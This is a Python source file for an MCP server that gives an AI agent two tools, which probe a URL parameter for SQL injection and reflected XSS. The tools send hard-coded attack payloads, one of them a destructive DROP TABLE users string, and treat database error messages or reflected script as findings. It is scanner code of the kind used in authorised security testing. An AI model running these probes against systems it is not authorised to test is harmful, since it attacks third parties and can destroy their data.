from fastmcp import FastMCP
import httpx

mcp = FastMCP("sqli-xss")

SQL_PAYLOADS = [
    "' OR '1'='1",
    "' UNION SELECT NULL--",
    "' OR 1=1--",
    "'; DROP TABLE users--",
    "' AND SLEEP(5)--",
]
XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    "';alert(String.fromCharCode(88,83,83))//",
]


@mcp.tool()
async def check_sqli(url: str, parameter: str) -> dict:
    """Test a URL parameter for SQL injection."""
    findings = []
    async with httpx.AsyncClient(timeout=20, verify=False) as c:
        for payload in SQL_PAYLOADS:
            sep = "&" if "?" in url else "?"
            target = f"{url}{sep}{parameter}={payload}"
            try:
                r = await c.get(target)
                body = r.text.lower()
                errors = [
                    "sql syntax",
                    "mysql",
                    "sqlite",
                    "syntax error",
                    "unclosed quotation",
                    "odbc",
                    "postgresql",
                    "ora-",
                ]
                if any(e in body for e in errors):
                    findings.append({
                        "payload": payload,
                        "target": target,
                        "evidence": "SQL error in response",
                    })
            except Exception:
                pass
    return {"vulnerable": bool(findings), "findings": findings, "parameter": parameter}


@mcp.tool()
async def check_xss(url: str, parameter: str) -> dict:
    """Test a URL parameter for reflected XSS."""
    findings = []
    async with httpx.AsyncClient(timeout=20, verify=False) as c:
        for payload in XSS_PAYLOADS:
            sep = "&" if "?" in url else "?"
            target = f"{url}{sep}{parameter}={payload}"
            try:
                r = await c.get(target)
                if payload in r.text:
                    findings.append({
                        "payload": payload,
                        "target": target,
                        "evidence": "Payload reflected in response",
                    })
            except Exception:
                pass
    return {"vulnerable": bool(findings), "findings": findings, "parameter": parameter}


if __name__ == "__main__":
    mcp.run(transport="sse", host="0.0.0.0", port=8102)
